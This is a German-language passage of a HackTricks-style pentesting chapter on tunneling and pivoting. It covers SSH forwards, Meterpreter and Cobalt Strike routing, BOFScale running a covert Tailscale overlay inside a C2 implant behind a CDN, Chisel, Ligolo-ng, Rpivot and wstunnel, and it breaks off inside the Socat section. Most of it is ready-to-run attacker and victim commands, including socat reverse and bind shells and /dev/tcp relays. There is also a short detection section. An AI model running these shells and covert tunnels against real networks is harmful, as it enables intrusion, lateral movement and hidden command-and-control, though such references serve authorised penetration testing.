# <span class="translation-source-anchor" id="tunneling-and-port-forwarding"></span>Tunneling und Portweiterleitung

{{#include ../banners/hacktricks-training.md}}

Wie du einen lokalen HTTP- oder TCP-Dienst über ein öffentliches Relay veröffentlichst, erfährst du unter [Lokale Dienste im Internet bereitstellen](expose-local-to-the-internet.md). Dieses Kapitel behandelt die Weiterleitung und das Pivoting zwischen Hosts.

## <span class="translation-source-anchor" id="nmap-tip"></span>Nmap-Tipp

> [!WARNING]
> Die Proxy-Unterstützung von Nmap ist auf TCP-Verbindungen beschränkt und wirkt sich nicht auf Ping-, Port- oder Betriebssystemerkennungsscans aus. Wenn sich der Scanner hinter einem SOCKS-Proxy befindet, **deaktiviere die Host-Erkennung** (`-Pn`) und verwende einen **TCP-Connect-Scan** (`-sT`).<sup>[[5]](#references)</sup>

## **Bash**

**Host -> Sprung -> InternalA -> InternalB**

Der letzte Befehl verwendet die Optionen `-u` und `-i` von Evil-WinRM, um das Konto und den WinRM-Host anzugeben; der standardmäßige WinRM-Port ist 5985.<sup>[[4]](#references)</sup>

```bash
# On the jump server connect the port 3333 to the 5985
mknod backpipe p;
nc -lvnp 5985 0<backpipe | nc -lvnp 3333 1>backpipe

# On InternalA accessible from Jump and can access InternalB
## Expose port 3333 and connect it to the winrm port of InternalB
exec 3<>/dev/tcp/internalB/5985
exec 4<>/dev/tcp/Jump/3333
cat <&3 >&4 &
cat <&4 >&3 &

# From the host, you can now access InternalB from the Jump server
evil-winrm -u username -i Jump
```

## **SSH**

OpenSSH kann X11-Verbindungen, beliebige TCP-Ports und Unix-Domain-Sockets über seinen verschlüsselten Kanal weiterleiten.<sup>[[6]](#references)</sup>

Grafische SSH-Verbindung (X)

`-Y` aktiviert vertrauenswürdige X11-Weiterleitung und `-C` fordert die Komprimierung der weitergeleiteten Daten an.<sup>[[6]](#references)</sup>

```bash
ssh -Y -C <user>@<ip> #-Y is less secure but faster than -X
```

### Remote-Port2Port

Neuen Port auf dem SSH-Server öffnen --> anderer Port

Die Remote-Weiterleitung (`-R`) lauscht auf dem SSH-Server und verbindet sich mit der lokalen Seite; die explizite Bind-Adresse legt fest, über welche Schnittstellen dieser Listener erreichbar ist.<sup>[[6]](#references)</sup>

```bash
ssh -R 0.0.0.0:10521:127.0.0.1:1521 user@10.0.0.1 #Local port 1521 accessible in port 10521 from everywhere
```

```bash
ssh -R 0.0.0.0:10521:10.0.0.1:1521 user@10.0.0.1 #Remote port 1521 accessible in port 10521 from everywhere
```

### Port2Port

Lokaler Port --> Kompromittierter Host (SSH) --> Third_box:Port

Die lokale Weiterleitung (`-L`) lauscht auf dem Client und verbindet sich von der Seite des SSH-Servers aus mit dem Ziel.<sup>[[6]](#references)</sup>

```bash
ssh -i ssh_key <user>@<ip_compromised> -L <attacker_port>:<ip_victim>:<remote_port> [-p <ssh_port>] [-N -f]  #This way the terminal is still in your host
#Example
sudo ssh -L 631:<ip_victim>:631 -N -f -l <username> <ip_compromised>
```

### <span class="translation-source-anchor" id="port2hostnet-proxychains"></span>Port-zu-Hostnetz (proxychains)

Lokaler Port --> Kompromittierter Host (SSH) --> Beliebiges Ziel

Die dynamische Weiterleitung (`-D`) erstellt einen lokalen SOCKS4/SOCKS5-Listener, dessen Verbindungen von der entfernten Seite aus geöffnet werden.<sup>[[6]](#references)</sup>

```bash
ssh -f -N -D <attacker_port> <username>@<ip_compromised> #All sent to local port will exit through the compromised server (use as proxy)
```

### <span class="translation-source-anchor" id="multi-hop-with-proxyjump"></span>Mehrere Hops mit ProxyJump

`-J`/`ProxyJump` verbindet sich über einen oder mehrere durch Kommas getrennte Jump-Hosts mit dem Ziel. Die Weiterleitungsoptionen gehören weiterhin zur abschließenden SSH-Verbindung. Daher öffnet der SOCKS-Listener unten Verbindungen zu Zielen von `internal-target` aus und nicht vom ersten Bastion-Host. Dadurch muss man sich nicht auf einem Jump-Host anmelden und dort einen zweiten SSH-Client starten.<sup>[[6]](#references)</sup>

```bash
# Reach the final SSH server through two bastions
ssh -J user1@jump1:22,user2@jump2:22 user3@internal-target

# Create a local SOCKS proxy whose connections exit from internal-target
ssh -J user1@jump1,user2@jump2 -N -D 127.0.0.1:1080 user3@internal-target
```

Host-spezifische Optionen für Jump-Hosts gehören in `~/.ssh/config`; über die Befehlszeile festgelegte Konfiguration für das Ziel wird nicht automatisch auf Zwischenhosts angewendet.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-port-forwarding"></span>Umgekehrte Portweiterleitung

Das ist nützlich, um Reverse Shells von internen Hosts über eine DMZ zu deinem Host zu erhalten:

Die Einstellung `GatewayPorts` des Servers legt fest, ob eine Remote-Weiterleitung über Loopback hinaus gebunden werden darf; der Standardwert ist `no`.<sup>[[7]](#references)</sup>

```bash
ssh -i dmz_key -R <dmz_internal_ip>:443:0.0.0.0:7000 root@10.129.203.111 -vN
# Now you can send a rev to dmz_internal_ip:443 and capture it in localhost:7000
# Note that port 443 must be open
# Also, remmeber to edit the /etc/ssh/sshd_config file on Ubuntu systems
# and change the line "GatewayPorts no" to "GatewayPorts yes"
# to be able to make ssh listen in non internal interfaces in the victim (443 in this case)
```

### VPN-Tunnel

Dieses Beispiel mit Root-Rechten erstellt Tunnelgeräte auf beiden Hosts. Der Server muss die Tun-Weiterleitung zulassen, und das ausgewählte Konto muss Zugriff auf das Tun-Gerät haben; `PermitRootLogin yes` ist eine Möglichkeit, hier das Konto `root` zu verwenden.<sup>[[6]](#references)[[7]](#references)</sup>\
`PermitRootLogin yes`\
`PermitTunnel yes`

```bash
ssh root@server -w any:any #This will create Tun interfaces in both devices
ip addr add 1.1.1.2/32 peer 1.1.1.1 dev tun0 #Client side VPN IP
ip link set tun0 up #Activate the client side network interface
ip addr add 1.1.1.1/32 peer 1.1.1.2 dev tun0 #Server side VPN IP
ip link set tun0 up #Activate the server side network interface
```

Weiterleitung auf dem Server aktivieren

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
iptables -t nat -A POSTROUTING -s 1.1.1.2 -o eth0 -j MASQUERADE
```

Auf der Client-Seite eine neue Route festlegen

```
route add -net 10.0.0.0/16 gw 1.1.1.1
```

> [!NOTE]
> **Sicherheit – Terrapin-Angriff (CVE-2023-48795)**  
> OpenSSH 9.6 führte eine Strict-KEX-Erweiterung ein, um dem Integritätsangriff von Terrapin in der frühen Transportphase entgegenzuwirken. Aktualisiere nach Möglichkeit beide Kommunikationspartner und befolge bei älteren Implementierungen die Empfehlungen des Herstellers, statt anzunehmen, dass ein weitergeleiteter Kanal allein durch die Versionsnummer geschützt ist.<sup>[[8]](#references)</sup>

## SSHUTTLE

Du kannst den gesamten **Datenverkehr** zu einem **Subnetz** über einen Host per **Tunnel** mit **SSH** leiten.\
Zum Beispiel den gesamten Datenverkehr weiterleiten, der an 10.10.10.0/24 geht

`sshuttle` ermöglicht transparentes Proxying über SSH und unterstützt die Auswahl von Subnetzen sowie einen benutzerdefinierten SSH-Befehl, wie unten gezeigt.<sup>[[9]](#references)</sup>

```bash
pip install sshuttle
sshuttle -r user@host 10.10.10.10/24
```

Mit einem privaten Schlüssel verbinden

```bash
sshuttle -D -r user@host 10.10.10.10 0/0 --ssh-cmd 'ssh -i ./id_rsa'
# -D : Daemon mode
```

## Meterpreter

Metasploits `portfwd` unterstützt lokale und entfernte Weiterleitungen. Das SOCKS-Proxy-Modul ist hingegen für die Verwendung mit Sitzungsrouten oder `autoroute` gedacht und lauscht in diesen Beispielen standardmäßig auf Port 1080.<sup>[[10]](#references)[[11]](#references)[[12]](#references)</sup>

### Port2Port

Lokaler Port --> Kompromittierter Host (aktive Sitzung) --> Third_box:Port

```bash
# Inside a meterpreter session
portfwd add -l <attacker_port> -p <Remote_port> -r <Remote_host>
```

### SOCKS

```bash
background# meterpreter session
route add <IP_victim> <Netmask> <Session> # (ex: route add 10.10.10.14 255.255.255.0 8)
use auxiliary/server/socks_proxy
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

Eine weitere Möglichkeit:

```bash
background #meterpreter session
use post/multi/manage/autoroute
set SESSION <session_n>
set SUBNET <New_net_ip> #Ex: set SUBNET 10.1.13.0
set NETMASK <Netmask>
run
use auxiliary/server/socks_proxy
set VERSION 4a
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

## Cobalt Strike

Der Beacon von Cobalt Strike kann SOCKS4a-/SOCKS5-Verbindungen über einen Beacon weiterleiten; `rportfwd` bindet auf dem kompromittierten Host, während `rportfwd_local` die Verbindung zum Ziel vom Cobalt-Strike-Client aus initiiert.<sup>[[13]](#references)[[14]](#references)</sup>

### SOCKS-Proxy

Öffnen Sie einen Port auf dem Teamserver an den Schnittstellen, über die der Beacon den Datenverkehr leiten soll.<sup>[[13]](#references)</sup>

```bash
beacon> socks 1080
[+] started SOCKS4a server on: 1080

# Set port 1080 as proxy server in proxychains.conf
proxychains nmap -n -Pn -sT -p445,3389,5985 10.10.17.25
```

### rPort2Port

> [!WARNING]
> In diesem Fall wird der **Port auf dem Beacon-Host geöffnet**, nicht auf dem Teamserver. Der Datenverkehr wird an den Teamserver und von dort an den angegebenen Host:Port gesendet.<sup>[[14]](#references)</sup>

```bash
rportfwd [bind port] [forward host] [forward port]
rportfwd stop [bind port]
```

Das Handbuch zur umgekehrten Portweiterleitung weist auf folgendes Verhalten hin:<sup>[[14]](#references)</sup>

- Die umgekehrte Portweiterleitung von Beacon ist darauf ausgelegt, **Datenverkehr zum Teamserver zu tunneln, nicht zur Weiterleitung zwischen einzelnen Rechnern**.
- Der Datenverkehr wird **innerhalb des C2-Datenverkehrs von Beacon getunnelt**, einschließlich P2P-Verbindungen.
- Hohe Portnummern umgehen in der Regel Beschränkungen für privilegierte Ports; die Richtlinien des Zielbetriebssystems und vorhandene Listener gelten jedoch weiterhin.

### <span class="translation-source-anchor" id="rport2port-local"></span>rPort2Port lokal

> [!WARNING]
> In diesem Fall wird der **Port auf dem Beacon-Host geöffnet**, nicht auf dem Teamserver. Der **Datenverkehr wird an den Cobalt-Strike-Client gesendet** (nicht an den Teamserver) und von dort an den angegebenen Host:Port.<sup>[[14]](#references)</sup>

```bash
rportfwd_local [bind port] [forward host] [forward port]
rportfwd_local stop [bind port]
```

## <span class="translation-source-anchor" id="yggdrasil-userspace-overlay-with-yggstack"></span>Yggdrasil-Userspace-Overlay mit yggstack

[Yggstack](https://github.com/yggdrasil-network/yggstack) verbindet sich ohne TUN-Schnittstelle oder Administratorrechte mit dem verschlüsselten IPv6-Mesh von Yggdrasil. Es stellt einen lokalen SOCKS5-Listener für Verbindungen in das Overlay sowie TCP-Weiterleitung in beide Richtungen bereit.<sup>[[64]](#references)</sup> Ein Pivot muss einen konfigurierten Peer erreichen können, und auch der Operator-Endpunkt muss dem Mesh beitreten, um dessen Overlay-Adresse erreichen zu können.<sup>[[65]](#references)</sup>

Erstellen Sie eine Konfiguration und fügen Sie im Abschnitt `Peers` eine erreichbare Peer-URI hinzu, und wählen Sie dann den SOCKS-Listener oder den Modus zur Freigabe eines Remote-Ports aus.<sup>[[64]](#references)[[65]](#references)</sup> Letzterer macht einen an `127.0.0.1:8080` gebundenen Dienst über Port `18080` der Yggdrasil-Adresse des Knotens erreichbar, nicht über das gewöhnliche Internet. In einem öffentlichen Mesh können andere Overlay-Knoten den freigegebenen Dienst erreichen; eine Peer-Verbindung stellt daher keine Zugriffskontrollgrenze dar.<sup>[[64]](#references)[[66]](#references)</sup> Die folgenden Befehle sind alternative Ausführungen desselben Knotens.<sup>[[64]](#references)</sup>

```bash
./yggstack -genconf > yggdrasil.conf
# Add a peer URI to the Peers section of yggdrasil.conf first.
./yggstack -useconffile yggdrasil.conf -socks 127.0.0.1:1080
./yggstack -useconffile yggdrasil.conf -remote-tcp 18080:127.0.0.1:8080
```

Ein Go-Agent kann den Userspace-Stack einbetten, statt einen separaten `yggstack`-Prozess zu starten. ESET dokumentierte eine Implementierung, die bei jedem Start eine neue Ed25519-Identität erzeugte und dadurch ihre Overlay-IPv6-Adresse änderte. Außerdem setzte sie `NodeInfo` auf einen leeren Wert und aktivierte `NodeInfoPrivacy`, um die offengelegten Knotenmetadaten zu begrenzen. Sie kommunizierte mit einem HTTPS-Endpunkt innerhalb des Meshs und konnte über ihre Overlay-Adresse einen lokalen TCP-Listener bereitstellen.<sup>[[64]](#references)[[67]](#references)</sup>

Das Overlay kann das endgültige Ziel in einer gewöhnlichen Egress-Ansicht verschleiern, nicht jedoch die Peer-Verbindungen oder die für direkte Peers sichtbare Quell-IP-Adresse. Yggdrasil bietet keine Anonymität.<sup>[[66]](#references)[[67]](#references)</sup> Unter [Netzwerkdatenschutz und anonyme Konnektivität](../privacy/network-privacy-and-anonymous-connectivity.md) wird der Unterschied zwischen verschlüsseltem Transport und Anonymität erläutert.

## <span class="translation-source-anchor" id="tailcat-accountless-userspace-tcp-forwarding"></span>Tailcat: kontoübergreifende TCP-Weiterleitung im Userspace

Tailcat verwendet die WireGuard-/NAT-Traversal-/DERP-Datenebene von Tailscale ohne dessen Steuerungsebene. Es benötigt weder ein Tailscale-Konto noch Administratorrechte und installiert keine Host-Routen und ändert auch nicht das DNS. Im Gegensatz zu [Tailscale Serve/Funnel](expose-local-to-the-internet.md#tailscale-funnel--serve) oder dem [BOFScale-Tailnet im Prozess](#bofscale---cdn-fronted-in-process-tailnet) gibt der Server eine *Tailcat-Adresse* über einen separaten Kanal weiter. Der Client verwendet diese Adresse, um einen Port zu erreichen, der vom Remote-Knoten bereitgestellt wird.<sup>[[62]](#references)</sup>

Für einen TCP-Dienst, der auf dem Remote-Knoten bereits an Port `4444` lauscht, starten Sie dort `serve` und übergeben die ausgegebene Adresse auf dem Client an `forward`. Der zweite Befehl bindet standardmäßig an `127.0.0.1:18080`, sodass sich ein lokaler Prozess, der nur normale TCP-Sockets unterstützt, mit diesem Loopback-Port verbinden kann, während Tailcat seinen Datenverkehr zum Remote-Port `4444` weiterleitet.<sup>[[62]](#references)</sup> Die Portnummern sind nicht speziell für Tailcat.<sup>[[62]](#references)</sup>

```bash
# Remote node with a service on localhost:4444
tailcat serve 4444
# Client node; replace the placeholder with the address printed above
tailcat forward <tc-address> 18080:4444
```

Die Adresse enthält den öffentlichen WireGuard-Schlüssel des Servers und in aktuellen Versionen standardmäßig einen vorinstallierten Schlüssel. Betrachten Sie sie als Zugangsdaten: Ein nicht eingeschränkter Server akzeptiert einen Peer, der die Adresse kennt. Eine kurzlebige Adresse funktioniert nicht mehr, sobald der Server beendet wird. Ein gespeicherter Schlüssel `default` sorgt dafür, dass ein einfaches `serve` bei späteren Starts dieselbe stabile Adresse wiederverwendet. Prüfen Sie daher die Startmeldung und schränken Sie Clients mit `serve --allow` ein, falls die Adresse offengelegt werden könnte.<sup>[[62]](#references)</sup>

Verbindungen können einen direkten UDP-Pfad oder ein DERP-Relay nutzen. Dadurch ist keine dedizierte C2-Domain erforderlich, aber die Netzwerkaktivität verschwindet dadurch nicht.<sup>[[62]](#references)[[63]](#references)</sup>

## <span class="translation-source-anchor" id="bofscale---cdn-fronted-in-process-tailnet"></span>BOFScale – CDN-gestütztes Tailnet im Prozess

[BOFScale](https://github.com/NetSPI/BOFscale) führt ein modifiziertes Tailscale-Overlay innerhalb eines Windows-C2-Implants aus, ohne einen TUN-Treiber oder Dienst zu installieren. Seine drei Komponenten sind ein asynchrones CGo-`c-shared`-`tailscaled`-BOF-PE, ein kleines C++-BOF-PE, das mit der lokalen API kommuniziert, und eine asynchrone `socksportfwd`-TCP-zu-SOCKS5-Brücke.<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="cdn-compatible-ts2021-and-derp"></span>CDN-kompatibles TS2021 und DERP

Tailscale verwendet normalerweise proprietäre HTTP-Upgrades für den auf Noise basierenden TS2021-Steuerkanal und das DERP-Relay. BOFScale behält diese Byte-Datenströme bei, überträgt sie jedoch in RFC-6455-WebSockets mit `Sec-WebSocket-Protocol: ts2021` oder `derp`, sodass ein vom Betreiber kontrollierter Headscale-/DERP-Ursprung hinter einem CDN liegen kann, das nur standardmäßige WebSocket-Upgrades akzeptiert. Der gepatchte Client versucht TS2021 nach HTTP `500` erneut über WebSockets, versucht DERP nach HTTP `426` erneut und sorgt dafür, dass der DERP-WebSocket-Dialer die Proxy-Konfiguration des Hosts berücksichtigt; der BOF setzt `TS_DEBUG_DERP_WS_CLIENT=1`, um den bekanntermaßen fehlschlagenden ersten Versuch zu überspringen.<sup>[[53]](#references)[[54]](#references)</sup>

Das CDN und der Origin-Proxy müssen WebSocket-Upgrades für `/ts2021` und `/derp` beibehalten, `/key` als gewöhnliches HTTP weiterleiten und interne Lese-/Schreib-Timeouts deaktivieren, da Relay-Sitzungen unbegrenzt lange offen bleiben können. Die bereitgestellte Headscale-Konfiguration aktiviert `verify_clients`, veröffentlicht ausschließlich die eingebettete DERP-Map des Betreibers und lässt `derp.urls` leer, um einen Rückfall auf von Tailscale betriebene Relays zu verhindern.<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="in-process-daemon-and-named-pipe-control"></span>Daemon im Prozess und Steuerung über benannte Pipes

Sofern nicht anders festgelegt, startet der BOF-Einstiegspunkt `tailscaled` mit `-tun=userspace-networking`, `-state mem:` und `-no-logs-no-support` und erstellt anschließend eine nach einer UUID benannte Pipe. Er leitet Go-stdout und -stderr über eine Betriebssystem-Pipe an die Beacon-Ausgabe-API weiter, sodass der vollständige Daemon und die Go-Laufzeit resident bleiben, während Zustand und Protokolle nicht in ein Tailscale-Verzeichnis geschrieben werden.<sup>[[53]](#references)[[54]](#references)</sup>

Der schlanke Client bildet die lokale Tailscale-API über diese Pipe mit HTTP/1.0 nach. Es öffnet die Pipe mit `SECURITY_SQOS_PRESENT | SECURITY_IMPERSONATION`, weil die `safesocket`-Schicht des Daemons den Pipe-Client imitiert, `Tailscale-Cap: 125` sendet und die lokale API den Funktionen `up`, `down`, `status`, Routenankündigung und Herunterfahren zuordnet.<sup>[[53]](#references)[[54]](#references)</sup>

> [!WARNING]
> Eine manuell gemappte Go-BOF-PE darf nicht entladen werden, nachdem der Daemon zum Herunterfahren aufgefordert wurde: Goroutinen der Laufzeitumgebung und des Garbage Collectors können weiterhin aus Speicher ausgeführt werden, den der Loader entmappt. Führen Sie `tailscaled` in einem entbehrlichen Prozess aus und beenden Sie diesen Prozess zur abschließenden Bereinigung.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="bridge-host-originated-traffic-through-userspace-socks5"></span>Vom Host ausgehenden Datenverkehr über Userspace-SOCKS5 weiterleiten

Eingehende Tailnet-Verbindungen und angekündigte Subnetzrouten funktionieren innerhalb des Userspace-Netzwerkstacks, aber normale Prozesse auf dem kompromittierten Host haben keine Betriebssystemroute in das Overlay. `socksportfwd` lauscht daher an einem TCP-Port, der für das Opfer erreichbar ist, handelt SOCKS5 `NO AUTH` mit dem Listener des Daemons unter `0.0.0.0:1080` aus, sendet für ein Tailnet-Ziel eine `CONNECT`-Anfrage und leitet beide Richtungen asynchron weiter. Ist das Ziel ein MagicDNS-Name, verwendet es `ATYP_DOMAIN`. Dadurch löst `tailscaled` den Namen auf, ohne ihn dem Windows-Resolver offenzulegen.<sup>[[53]](#references)[[54]](#references)</sup>

Ein minimaler Ablauf für den Operator ist unten dargestellt; sowohl der Operator-Knoten als auch das Implantat müssen die gepatchten Binärdateien verwenden, da Standard-Tailscale dieses CDN-Design nicht unterstützt.<sup>[[53]](#references)[[54]](#references)</sup>

```bash
HEADSCALE_HOSTNAME=<cdn-hostname> docker compose up
# Start tailscaled as an asynchronous BOF and copy its printed pipe name
tailscaled
tailscale --socket '\\.\pipe\<uuid>' up --auth-key <key> --login-server https://<cdn-hostname>
tailscale --socket '\\.\pipe\<uuid>' set --advertise-routes <victim-cidr>
socksportfwd --t <operator-magicdns-name> --tp 8888 --p 8888
```

Die lokale Weiterleitung kann den scheinbaren Authentifizierungs-Listener vom Relay-Tool trennen: Ein Rechner wird dazu gebracht, sich am gebundenen Port des kompromittierten Hosts zu authentifizieren; anschließend wird die Verbindung über das Tailnet an `ntlmrelayx` weitergeleitet und von dort an AD CS, LDAP, HTTP, SMB oder ein anderes kompatibles Ziel weitergeleitet. Weitere Informationen finden Sie unter [WebDAV-NTLM-Erzwingung](../windows-hardening/ntlm/places-to-steal-ntlm-creds.md#webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie) und [ESC8-Relay an AD CS](../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8) zu den stages der jeweiligen Schwachstellen; BOFScale dient lediglich als Transport.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="detection"></span>Erkennung

Achten Sie auf die Kombination der Indikatoren statt auf einen einzelnen schwachen Hinweis: eine Go-Laufzeitumgebung in einem Prozess, der normalerweise nicht auf Go basiert, eine UUID-Pipe mit permissivem SDDL `D:(A;;GA;;;WD)`, ein unerwarteter `0.0.0.0:1080`-SOCKS-Listener und langlebige TLS-WebSockets zu CDN-Adressen. Bei TLS-Inspektion sollten Sie `Sec-WebSocket-Protocol: derp` oder `ts2021` markieren, wenn der besitzende Prozess kein autorisierter `tailscaled`-Dienst ist. Die `bofscale.yar`-Regeln des Repositorys enthalten Speicher-Signaturen für alle drei BOF-PE-Komponenten.<sup>[[53]](#references)[[54]](#references)</sup>

## reGeorg

[https://github.com/sensepost/reGeorg](https://github.com/sensepost/reGeorg)

Das Projekt stellt Web-Tunnel-Endpunkte wie `tunnel.aspx`, `tunnel.ashx`, `tunnel.jsp` und `tunnel.php` bereit. Laden Sie einen unterstützten Endpunkt hoch, bevor Sie den lokalen Proxy starten.<sup>[[15]](#references)</sup>

```bash
python reGeorgSocksProxy.py -p 8080 -u http://upload.sensepost.net:8080/tunnel/tunnel.jsp
```

## Chisel

Sie können es von der Releases-Seite von [https://github.com/jpillora/chisel](https://github.com/jpillora/chisel)\
herunterladen. Chisel überträgt TCP-/UDP-Datenverkehr über HTTP mithilfe einer SSH-geschützten Verbindung. Verwenden Sie kompatible Client-/Server-Builds und überprüfen Sie die Befehlssyntax der ausgewählten Version.<sup>[[16]](#references)</sup>

### SOCKS

```bash
./chisel server -p 8080 --reverse #Server -- Attacker
./chisel-x64.exe client 10.10.14.3:8080 R:socks #Client -- Victim
#And now you can use proxychains with port 1080 (default)

./chisel server -v -p 8080 --socks5 #Server -- Victim (needs to have port 8080 exposed)
./chisel client -v 10.10.10.10:8080 socks #Attacker
```

### <span class="translation-source-anchor" id="port-forwarding"></span>Portweiterleitung

```bash
./chisel_1.7.6_linux_amd64 server -p 12312 --reverse #Server -- Attacker
./chisel_1.7.6_linux_amd64 client 10.10.14.20:12312 R:4505:127.0.0.1:4505 #Client -- Victim
```

## wstunnel

[`wstunnel`](https://github.com/erebe/wstunnel) leitet statische oder dynamische Verbindungen über WebSocket, HTTP/2 oder WebTransport (HTTP/3 über QUIC) weiter. Aktuelle Builds unterstützen TCP, UDP, Unix-Sockets, stdio, SOCKS5, HTTP-Proxying und Linux-Listener für transparente Proxys im Forward- und Reverse-Modus.<sup>[[52]](#references)</sup>

### Reverse-SOCKS5-Pivot

Führe den Server auf dem Angreifer aus und lasse den Pivot mit `-R` eine ausgehende Verbindung herstellen. In dieser Richtung wird der SOCKS5-Listener auf dem **Server** erstellt, während angeforderte Verbindungen vom Netzwerk des **Clients/Pivots** ausgehen.<sup>[[52]](#references)</sup>

```bash
# Attacker: use a certificate valid for pivot.example
wstunnel server --tls-certificate cert.pem --tls-private-key key.pem wss://0.0.0.0:443

# Pivot: expose an attacker-side, loopback-only SOCKS5 listener
wstunnel client --tls-verify-certificate \
  -R 'socks5://127.0.0.1:1080' wss://pivot.example:443

# Attacker
proxychains nmap -n -Pn -sT -p 445,3389 10.10.10.0/24
```

Ein statischer Reverse-Forward verwendet dieselbe Richtung. Beispielsweise macht Folgendes `10.10.10.20:445`, wie es über den Pivot erreichbar ist, auf dem Loopback-Port `8445` des Angreifers verfügbar:<sup>[[52]](#references)</sup>

```bash
wstunnel client --tls-verify-certificate \
  -R 'tcp://127.0.0.1:8445:10.10.10.20:445' wss://pivot.example:443
```

### <span class="translation-source-anchor" id="egress-and-transport-details"></span>Egress- und Transportdetails

- Füge dem Client `-p http://user:pass@proxy:8080` hinzu, um einen expliziten HTTP-Proxy zu passieren. Verwende in Clients wie `curl` `socks5h://127.0.0.1:1080` (oder aktiviere in der Anwendung proxied DNS), damit interne Namen jenseits des Tunnels aufgelöst werden, anstatt an den lokalen Resolver weitergegeben zu werden.<sup>[[52]](#references)</sup>
- `wss://` aktiviert WebSocket mit TLS-Verschlüsselung. Ein `https://`-Client verwendet HTTP/2, aber Pufferung oder die Konvertierung in HTTP/1 durch Reverse-Proxys/CDNs unterbricht häufig den bidirektionalen Datenstrom. Für Tests in diesem Modus sollte der wstunnel-Server direkt erreichbar sein.<sup>[[52]](#references)</sup>
- `wts://` aktiviert WebTransport über QUIC. Starte den Server mit `--enable-webtransport` (oder einer `wts://`-Listen-URL) und erlaube UDP auf dem Listening-Port. Dieser Modus kann keinen herkömmlichen HTTP-`CONNECT`-Proxy durchlaufen, da dieser Proxy TCP überträgt.<sup>[[52]](#references)</sup>

> [!WARNING]
> Das Upstream-Projekt warnt davor, das eingebettete selbstsignierte Zertifikat als Datenschutzmaßnahme zu betrachten. Verwende vorzugsweise ein gültiges benutzerdefiniertes Zertifikat zusammen mit `--tls-verify-certificate` (oder mTLS), beschränke Proxy-Listener auf Loopback, sofern kein Fernzugriff beabsichtigt ist, und tunnle bereits sichere Protokolle, wenn Vertraulichkeit wichtig ist.<sup>[[52]](#references)</sup>

## Ligolo-ng

[https://github.com/nicocha30/ligolo-ng](https://github.com/nicocha30/ligolo-ng)

Die Ligolo-ng-Schnellstartanleitung beschreibt eine TUN-Schnittstelle auf dem Proxy, die Validierung des Zertifikat-Fingerabdrucks für den Agenten und die Routenkonfiguration für das getunnelte Netzwerk.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="tunneling"></span>Tunneln

```bash
# Start proxy server and automatically generate self-signed TLS certificates -- Attacker
sudo ./proxy -selfcert
# Create an interface named "ligolo" -- Attacker
interface_create --name "ligolo"
# Print the currently used certificate fingerprint -- Attacker
certificate_fingerprint
# Start the agent with certification validation -- Victim
./agent -connect <ip_proxy>:11601 -v -accept-fingerprint <fingerprint>
# Select the agent -- Attacker
session
1
# Start the tunnel on the proxy server -- Attacker
tunnel_start --tun "ligolo"
# Display the agent's network configuration -- Attacker
ifconfig
# Create a route to the agent's specified network -- Attacker
interface_add_route --name "ligolo" --route <network_address_agent>/<netmask_agent>
# Display the tun interfaces -- Attacker
interface_list
```

### <span class="translation-source-anchor" id="agent-binding-and-listening"></span>Agentenbindung und -Listener

Ligolo-ng kann auf dem Agenten Listener hinzufügen, die an eine proxyseitige Adresse weiterleiten. Außerdem kann der reservierte Bereich `240.0.0.0/4` geroutet werden, um agentenlokale Dienste zu erreichen.<sup>[[18]](#references)[[19]](#references)</sup>

```bash
# Establish a tunnel from the proxy server to the agent
# Create a TCP listening socket on the agent (0.0.0.0) on port 30000 and forward incoming TCP connections to the proxy (127.0.0.1) on port 10000 -- Attacker
listener_add --addr 0.0.0.0:30000 --to 127.0.0.1:10000 --tcp
# Display the currently running listeners on the agent -- Attacker
listener_list
```

### <span class="translation-source-anchor" id="access-agents-local-ports"></span>Auf lokale Ports des Agenten zugreifen

```bash
# Establish a tunnel from the proxy server to the agent
# Create a route to redirect traffic for 240.0.0.1 to the Ligolo-ng interface to access the agent's local services -- Attacker
interface_add_route --name "ligolo" --route 240.0.0.1/32
```

## Rpivot

[https://github.com/klsecservices/rpivot](https://github.com/klsecservices/rpivot)

Rpivot startet den Reverse-Tunnel vom Opfer aus und stellt einen SOCKS4-Proxy auf der Loopback-Adresse des Angreifers bereit. Die README dokumentiert außerdem Zugangsdaten für NTLM-Proxys und Hash-Optionen.<sup>[[20]](#references)</sup>

```bash
attacker> python server.py --server-port 9999 --server-ip 0.0.0.0 --proxy-ip 127.0.0.1 --proxy-port 1080
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999
```

Pivot über **NTLM-Proxy**

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --password P@ssw0rd
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --hashes 9b9850751be2515c8231e5189015bbe6:49ef7638d69a01f26d96ed673bf50c45
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

Socat kombiniert Adresstypen wie `TCP-LISTEN`, `EXEC`, `SOCKS4A`, `OPENSSL` und `PROXY`; die folgenden Beispiele kombinieren diese dokumentierten Endpunkte.<sup>[[21]](#references)</sup>

### Bind-Shell

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP4:<victim_ip>:1337
```

### Reverse-Shell

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

### Port2Port

```bash
socat TCP4-LISTEN:<lport>,fork TCP4:<redirect_ip>:<rport> &
```

### <span class="translation-source-anchor" id="port2port-through-socks"></span>Port2Port über SOCKS

```bash
